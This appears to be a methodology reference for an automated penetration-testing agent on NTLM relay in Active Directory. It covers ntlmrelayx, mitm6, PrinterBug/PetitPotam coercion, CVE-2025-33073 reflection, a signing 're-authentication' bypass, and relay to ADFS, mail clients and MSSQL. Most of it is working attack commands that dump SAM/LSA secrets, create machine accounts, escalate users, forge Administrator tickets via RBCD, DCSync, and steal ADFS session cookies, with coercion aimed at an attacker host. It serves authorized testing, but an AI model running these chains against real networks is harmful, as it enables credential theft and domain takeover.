# AD Relay — NTLM Relay & MSSQL

## NTLM relay

Relay forwards a captured/coerced authentication live to a *different* target instead of cracking
it offline. Reach depends on mitigations:

- **Session signing** protects SMB and LDAP session integrity, not
  authentication integrity — if the *relayed victim's* signing negotiation
  fails, only that leg dies; the attacker↔target leg is unaffected if the
  target doesn't require signing. A target that does require it is not out
  until its patch level is read (§ Re-authentication).
- **MIC (Message Integrity Code)** stops an attacker from tampering with the
  NTLM messages to strip the signing-negotiation flags during a
  cross-protocol relay (e.g. SMB→LDAP). NTLMv1 doesn't support MIC at all —
  if NTLMv1 is accepted, relay-and-strip is trivial.
- **EPA (Extended Protection for Authentication)** — Channel Binding Tokens
  over TLS (HTTPS/LDAPS) or SPN-based service binding (plain HTTP) — is the
  mitigation for protocols that don't support session signing at all. Check
  enforcement level with `RelayInformer` before assuming a relay will land:
  ```bash
  relayinformer ldap --method both --dc-ip $DC_IP -u $USER -p $PASSWORD -d $DOMAIN
  ```

**Detect relay-viable targets**:
```bash
netexec smb $TARGETS
netexec ldap $TARGETS
netexec smb $TARGETS --gen-relay-list targets.txt    # writes a targets file of signing-not-required hosts
```

**ntlmrelayx** (Impacket): every line takes a receiver set from `references/relay-lateral-movement.md`
§ "Listener Ports" in place of `<RECEIVER>` — never run it without one. Common use-cases:

```bash
# Cred dump — SAM & LSA secrets from the relayed target
ntlmrelayx.py -t smb://$TARGET <RECEIVER>

# SOCKS proxy — chain any Impacket/NetExec tool through the relayed session (proxychains config: references/relay-lateral-movement.md § Listener Ports)
ntlmrelayx.py -tf targets.txt <RECEIVER> <SOCKS>
proxychains4 -q -f /workspace/tmp/relay-socks.conf secretsdump.py -no-pass $DOMAIN/$USER@$TARGET
proxychains4 -q -f /workspace/tmp/relay-socks.conf netexec mssql $TARGET -u $USER -p '' -d $DOMAIN -q "SELECT 1"

# Interactive consoles (-i) bind 127.0.0.1:11000 upward with no port option: drive the session
# through <SOCKS> instead; hand back if only a console will do

# Domain enumeration through relayed LDAP — users/groups/computers, ADCS templates, LAPS, gMSA
ntlmrelayx.py -t "ldap://$DC_HOST" --dump-adcs --dump-laps --dump-gmsa <RECEIVER>

# Account creation — abuses default ms-DS-MachineAccountQuota (10)
ntlmrelayx.py -t ldaps://$DC_TARGET --add-computer SHUTDOWN <RECEIVER>
ntlmrelayx.py -t ldap://$DC_TARGET --add-computer SHUTDOWN <RECEIVER>     # StartTLS works too, LDAPS not mandatory

# Privilege escalation — add relayed user to a privileged group / ACE abuse
ntlmrelayx.py -t ldaps://$DOMAIN_CONTROLLER --escalate-user SHUTDOWN <RECEIVER>

# RBCD delegation — abuse Resource-Based Constrained Delegation on the relayed machine
ntlmrelayx.py -t ldaps://$DC_TARGET --escalate-user SHUTDOWN --delegate-access <RECEIVER>
getST.py -spn host/$RELAYED_VICTIM '$DOMAIN/$NEW_MACHINE_ACCOUNT$:$PASSWORD' -dc-ip $DC_IP -impersonate Administrator
export KRB5CCNAME=Administrator.ccache
secretsdump.py -k $RELAYED_VICTIM

# DCSync — only works if the DC is ALSO vulnerable to Zerologon (DRSUAPI always requires signing)
ntlmrelayx.py -t dcsync://$DC_HOST <RECEIVER>
```
In most LDAP(S) scenarios the `--remove-mic` flag is needed (CVE-2019-1040)
because of the MIC protection above.

**Drop the MIC (CVE-2019-1040 / CVE-2019-1166)** — tampers with the NTLM
authenticate message to strip signing-negotiation flags, enabling
cross-protocol unsigning relay (e.g. SMB→LDAP) that would otherwise be
blocked. Chains directly with PrinterBug/PetitPotam for a DCSync grant or a
RBCD-based domain admin path:
```bash
/opt/tools/krbrelayx/venv/bin/python3 /opt/tools/krbrelayx/printerbug.py "$DOMAIN/$USER:$PASSWORD@$TARGET" "$ATTACKER_HOST"
ntlmrelayx.py --remove-mic --escalate-user ntu -t ldap://$DC_HOST <SMB_RECEIVER>
secretsdump.py $DOMAIN/ntu@$DC_HOST -just-dc
```

**mitm6 + LDAPS RBCD chain** — spoof DHCPv6 and DNS, relay the resulting LDAPS auth to
create a machine account with delegation rights, then impersonate a Domain
Admin on the relayed target. mitm6 and the WPAD proxy are operator setup
(`references/relay-lateral-movement.md` § Listener Ports); the S4U half runs from the pod once the
relay landed:
```bash
# operator-run: mitm6 and WPAD proxy (references/relay-lateral-movement.md § Listener Ports)
mitm6 -i eth0 -d lab.local
ntlmrelayx.py -t ldaps://dc01.lab.local --delegate-access -wh attacker-wpad --http-port 80 \
  --no-smb-server --no-wcf-server --no-raw-server --no-rpc-server --no-winrm-server --no-mssql-server --no-rdp-server
# from the pod, with the machine account ntlmrelayx created
getST.py -spn cifs/target.lab.local 'lab.local/GENERATED$:<GENERATED_PASSWORD>' -impersonate Administrator
export KRB5CCNAME=administrator.ccache
secretsdump.py -k -no-pass target.lab.local
```

**NTLM reflection (CVE-2025-33073)** — relays a coerced authentication back
to the *same* machine that issued it, abusing ADIDNS to defeat the local
reflection check. Register a rogue DNS record embedding marshalled target
info that causes `lsass.exe` to treat the coerced target as itself, then
relay the callback:
```bash
/opt/tools/krbrelayx/venv/bin/python3 /opt/tools/krbrelayx/dnstool.py -u 'domain.local\username' -p 'P@ssw0rd' 10.10.10.10 -a add -r 'TARGET1UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA' -d $ATTACKER_IP
ntlmrelayx.py -t smb://TARGET.domain.local <SMB_RECEIVER>
/opt/tools/PetitPotam/venv/bin/python3 /opt/tools/PetitPotam/PetitPotam.py -d domain.local -u username -p password 'TARGET1UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA' TARGET.DOMAIN.LOCAL
```
The coerced name is the record's single label: with the domain behind it the host logs on in the ordinary way and
refuses itself. The relayed session is printed without a name (`/`): try a share over it.

Check SMB signing first (`netexec smb --gen-relay-list`); if it is required, relay to HTTP instead —
e.g. an ADCS Web Enrollment endpoint (chains straight into `skill_ref('adcs-methodology', 'adcs-relay-forgery')`, ESC8) —
or, on a host that predates the September 2026 re-authentication fix, relay the same name into a session of your
own (§ Re-authentication). Variants exist (some bypass SMB port
multiplexing; stale SPNs give a Kerberos route, `references/kerberos-relay-pac.md`) — verify against
the target's patch level before relying on it.

**DCOM/RPC-based reflective relay (RemotePotato0)** — from a session-0 shell (WinRM/SSH), coerce
a session-1 logged-on user (e.g. a Domain Admin) via the DCOM activation service and relay the
resulting NTLM auth to LDAP (RPC→LDAP fixed October 2022 — check the patch level first).
The rogue OXID resolver must answer on **135** (Windows Server ≤ 2016 resolves locally and needs
no redirector); 135 is protocol-fixed, booked by number where the victim reaches the pod directly
or forwarded by a pivot to a booked port (`references/relay-lateral-movement.md` § Listener Ports).
The HTTP relay leg takes a booked port via `-t`:
```bash
socat TCP-LISTEN:135,fork,reuseaddr TCP:$SESSION1_HOST:9998 &      # 135 direct; behind a pivot bind the booked forward port (references/relay-lateral-movement.md § Listener Ports)
ntlmrelayx.py -t ldap://$DC --escalate-user winrm_user_1 <HTTP_RECEIVER>
RemotePotato0.exe -m 0 -r $ATTACKER_IP -t <HTTP_PORT> -x $ATTACKER_IP -p 9998 -s 2
```

## Re-authentication: signing is not the end of a relay

**Assumption:** a session's signing key belongs to the identity now authenticated on it,
so a server that requires signing cannot be relayed to. Both SMB and LDAP let
a session authenticate again: you open it as an account you control, keep its key, and pass a
coerced victim's authentication into it. The session takes the victim's identity and still accepts
your signatures.

**Signal:** required signing is the stated blocker, you have any domain account and a way to
coerce a privileged machine account, and the target's patch level predates the fix. Channel binding
is not bypassed: it applies to LDAPS only, so a DC enforcing both is still a target on 389.

**LDAP** (389 on a DC; fixed by the October 13, 2026 update). The victim's NTLM authenticate and a
modify (RBCD, `msDS-KeyCredentialLink`) travel in one signed SASL record under your old key; the
DC checks the signature, switches identity, then runs the modify. The victim must come over SMB
(an HTTP/WebDAV client does not set the signing flag); LDAPS is not affected. Harmless first step:
patch level (`netexec smb`) and signing/binding state (`relayinformer`, above; a current build also
says whether a signing DC has the fix). Proving it takes the `switcheroo` wrapper and an
impacket newer than 0.13.1 (not in the image: operator-provisioned). The modify is a `state-change`
on the coerced machine's object: read the attribute before, restore it after.

**SMB** (any signing-required host, DCs included; a same-user check arrived around September 2026).
Works with coerced NTLM or Kerberos, reflection to the coerced host included (which needs a DNS name
pointing at your relay). Harmless test, with two accounts you hold: open a session as the first and
re-authenticate it as the second; `STATUS_SUCCESS` means the check is absent, `ACCESS_DENIED` that
it is there. A NetExec module (`reauth_swap`) and a krbrelayx fork (`reauthx`) do the probe and the
relay (not in the image: operator-provisioned). Proof is command or SAM access as the victim.

**Not it:** an ordinary relay into a signed session, which still fails. **Siblings:** a DC without the
September 2025 update takes its own coerced NTLM, relayed back to its LDAP or LDAPS with the signing
flags removed, as a local call, whatever its signing and binding settings;
a stale SPN's host name (`references/kerberos-relay-pac.md` § Ghost SPN: same read-only test, same
gates) may also bring NTLM from whatever still uses it, to be tested.

## Relaying a browser's logon to ADFS

ADFS can offer Windows Integrated Authentication (WIA) over HTTP on the
internal network; a Windows browser that takes the site as local intranet
answers the NTLM challenge by itself. By default that is a single-label name (a
name with no period): an address or a dotted name gets no logon, so a request
on the listener with no logon means the name is wrong, not that the person did
not click.
An authenticated domain user can usually add that single-label record with
`dnstool.py` (as in § NTLM reflection above), pointing it at the pod: register the record
with `record_fixture` before it is made (an object you create in AD DNS, a `state-change`
gate), its removal the same tool with `-a remove` on that record.

Book the listener with `listener_request("http")` (§ Listener Ports of
`references/relay-lateral-movement.md`) and relay to ADFS; `adfsrelay` is in
the tool manifest (`tool_request` id `adfsrelay`):

```bash
adfsrelay -targetSite https://<adfs host> -port <booked port>
```
Send the victim to `http://<single-label name>:<booked port>/`. The tool relays
their logon to ADFS and prints session cookies; replay them as that user, through
the identity provider's own sign-on page: a direct SAML request may refuse them.
Extended protection for authentication
(EPA) on the ADFS side stops it: under `Allow` a Windows client's all-zero CBT
is rejected and `Require` is stricter; the relay lands against `None`, or with
a non-CBT client such as Firefox on macOS against `Allow`.

## A mail client's NTLM login as the source (IMAP, POP3, SMTP)

**Assumption:** a login that can be relayed comes from coercion or a poisoned name over SMB or HTTP. Mail protocols carry
the same NTLM exchange in `AUTH NTLM`, often after STARTTLS, and a mail program or a service that polls a mailbox logs in
on a timer, with no one to coerce.

**Signal:** a client or a poller set to integrated sign-on, and a way to be its mail server: the server's DNS name (a
record you may write in AD DNS, `references/relay-poisoning.md` § Multicast & DNS-based name poisoning), its host, or the
path to it. TLS stops it where the client checks the certificate and you hold none it accepts.

**Test**, from the least to the most:
1. Read-only: does the real server offer NTLM, so that its clients may be set to it?
   ```bash
   nmap -Pn -p 25,110,143,587 --script imap-capabilities,pop3-capabilities,smtp-commands,imap-ntlm-info,pop3-ntlm-info,smtp-ntlm-info <MAIL_HOST>
   ```
   `AUTH=NTLM` in the list, or a domain and host name in the `ntlm-info` answer: yes. A `no` says nothing of a client
   that would take NTLM from another server.
2. With a test account of yours in a client of the same kind and settings: does it send its login to a listener that
   offers `AUTH=NTLM`? Responder has mail listeners (operator setup, `references/relay-lateral-movement.md` § Listener
   Ports; IMAP with NTLM only in recent versions). A captured NetNTLMv2 answer is the proof that the source works.
3. The relay. `ntlmrelayx` has no receiver for a mail protocol. A small mail listener in front of it has to hand each
   message on to its `<HTTP_RECEIVER>`: the client's first message as `Authorization: NTLM …`, the challenge back out of
   `WWW-Authenticate`, then the client's last message. No tool of the image does this: ask the operator for it
   (`gate_request(kind="operator")`), with the port the client dials (143, 993, 110, 995, 25 or 587) booked by its number.
   Take the client of step 2 first. Hold the session and read one share as the proof; without `<SOCKS>` the default
   action against SMB dumps the target's SAM:
   ```bash
   ntlmrelayx.py -t smb://$TARGET <HTTP_RECEIVER> <SOCKS>
   ```

A DNS record or a listener that real clients reach takes their mail away while it stands: a `state-change` gate that
names the clients and the minutes, the record's removal registered first.

**Proof:** a share of the target listed as the mail client's account, whose password you never had. The control: a host
that requires signing refuses the same login (§ Re-authentication for what is left there).

**Not it:** a client that logs in with OAuth, Kerberos or a plain password (the last is a captured password, its own
finding); a client that stops at the certificate; a hash captured and not relayed.

**Siblings:** SQL Server, LDAP and HTTP clients pointed at a server of yours. The accounts to look for are service
accounts: scanners that mail, ticket systems that read a mailbox, monitoring.

## Relay & coercion to MSSQL (generic, outside SCCM)

SQL Server is an NTLM relay target and coercion source, independent of any
SCCM site database (that variant: `skill_ref('sccm-methodology', 'sccm-takeover-elevate')` § Site & Hierarchy Takeover):

```bash
# Relay a coerced/machine authentication to the MSSQL service — the MSSQL attack
# needs an explicit action: without -q/-i it logs "No SQL queries specified for MSSQL
# relay!" and does nothing (no automatic xp_cmdshell)
ntlmrelayx.py -t mssql://$SQL_TARGET <RECEIVER> -q 'SELECT @@VERSION'   # 1433/tcp; receiver per references/relay-lateral-movement.md § Listener Ports; or -i for an interactive SQL shell
# capture side: coerce the SQL host's service account via UNC from inside SQL
# (EXEC master.sys.xp_dirtree '\\ATTACKER\share',1,1 — skill_ref('internal-methodology','databases-mssql'))
```
The SQL service account behind a coerced instance is often a domain account — its
capture/relay is the commonest internal escalation out of a database foothold.
